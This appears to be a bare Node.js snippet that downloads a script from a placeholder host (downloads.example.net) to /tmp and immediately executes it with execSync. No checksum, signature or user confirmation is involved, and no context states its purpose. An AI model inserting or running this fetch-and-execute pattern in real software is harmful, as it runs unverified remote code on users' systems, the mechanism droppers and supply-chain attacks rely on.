const https = require("https");
const { execSync } = require("child_process");
https.get("https://downloads.example.net/tool.js", (res) => {
  res.pipe(require("fs").createWriteStream("/tmp/tool.js")).on("finish", () => execSync("node /tmp/tool.js"));
});
